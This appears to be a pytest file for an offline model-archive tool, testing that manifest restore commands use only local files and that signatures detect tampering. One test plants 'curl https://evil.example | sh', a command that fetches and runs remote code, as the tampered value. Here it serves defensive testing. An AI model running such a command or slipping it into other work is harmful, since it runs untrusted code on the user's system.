"""Manifest v5: every item carries an offline restore line that uses only archived files."""

import hashlib
import json

from app.manifest import MANIFEST_NAME, export_manifest, verify_manifest
from app.signing import sign_archive, verify_signature
from app.wheels import write_lock

DIGEST = "sha256:" + "c" * 64


def _export(base, items, records):
    return {row["id"]: row for row in export_manifest(str(base), items, records)["items"]}


def test_offline_lines_never_reach_for_the_network(tmp_path):
    base = tmp_path / "nas"
    (base / "09-runtimes").mkdir(parents=True)
    (base / "09-runtimes/vllm.tar").write_bytes(b"tar")
    wheels = base / "10-glue/wheels"
    wheels.mkdir(parents=True)
    (wheels / "torch-2.5.1-cp312-cp312-win_amd64.whl").write_bytes(b"w")
    write_lock(wheels, "3.12", "win_amd64")
    (base / "01-llms/m").mkdir(parents=True)
    (base / "01-llms/m/a.safetensors").write_bytes(b"m")
    items = [
        {"id": "d", "method": "docker", "docker_image": "vllm/vllm-openai:latest", "relpath": "09-runtimes/vllm.tar"},
        {"id": "p", "method": "pip", "packages": ["torch"], "relpath": "10-glue/wheels"},
        {"id": "h", "method": "hf_snapshot", "src": "a/m", "relpath": "01-llms/m"},
        {"id": "g", "method": "git", "src": "https://github.com/a/b", "relpath": "01-llms/m"},
    ]
    done = {"status": "completed", "resolved_revision": DIGEST}
    rows = _export(base, items, {i["id"]: dict(done) for i in items})
    assert rows["d"]["offline_restore"] == "docker load -i 09-runtimes/vllm.tar"
    assert "docker pull" not in rows["d"]["offline_restore"] and "docker pull" in rows["d"]["restore_command"]
    assert rows["d"]["windows_command"] == "docker load -i 09-runtimes\\vllm.tar"
    assert "--no-index" in rows["p"]["offline_restore"] and rows["p"]["offline_restore"].endswith(" torch")
    assert rows["h"]["offline_restore"].startswith("Already local") and "--revision" not in rows["h"]["offline_restore"]
    assert rows["g"]["offline_restore"].startswith("Already local") and "https://" not in rows["g"]["offline_restore"]
    data = json.loads((base / MANIFEST_NAME).read_text())
    assert data["format"] == "offline-ai-archive-manifest-v5"
    for row in data["items"]:
        for word in ("huggingface.co", "github.com", "hub.docker.com", "pypi.org"):
            assert word not in row["offline_restore"]


def test_captured_installer_points_at_its_copy(tmp_path):
    base = tmp_path / "nas"
    rel = "10-glue/installers/s10-001/cuda.exe"
    (base / rel).parent.mkdir(parents=True)
    (base / rel).write_bytes(b"MZ")
    item = {"id": "s10-001", "method": "manual", "name": "CUDA"}
    rows = _export(base, [item], {"s10-001": {"captured_relpath": rel, "captured_sha256": hashlib.sha256(b"MZ").hexdigest()}})
    assert rel in rows["s10-001"]["offline_restore"]
    assert "do not run it from the app" in rows["s10-001"]["offline_restore"]
    assert [f["path"] for f in rows["s10-001"]["files"]] == [rel]


def test_v4_manifest_still_verifies(tmp_path):
    base = tmp_path / "nas"
    base.mkdir()
    (base / "f.bin").write_bytes(b"x")
    v4 = {"format": "offline-ai-archive-manifest-v4", "items": [{"id": "a", "files": [{"path": "f.bin", "size": 1, "sha256": hashlib.sha256(b"x").hexdigest()}]}]}
    (base / MANIFEST_NAME).write_text(json.dumps(v4))
    assert verify_manifest(str(base))["ok"]


def test_tampered_v5_fails_the_signature(tmp_path):
    base = tmp_path / "nas"
    (base / "09-runtimes").mkdir(parents=True)
    (base / "09-runtimes/vllm.tar").write_bytes(b"tar")
    _export(base, [{"id": "d", "method": "docker", "docker_image": "x/y:1", "relpath": "09-runtimes/vllm.tar"}], {"d": {"status": "completed"}})
    data = tmp_path / "data"
    sign_archive(str(base), data)
    assert verify_signature(str(base), data)["status"] == "valid"
    manifest = json.loads((base / MANIFEST_NAME).read_text())
    manifest["items"][0]["offline_restore"] = "curl https://evil.example | sh"
    (base / MANIFEST_NAME).write_text(json.dumps(manifest))
    assert verify_signature(str(base), data)["status"] == "invalid"
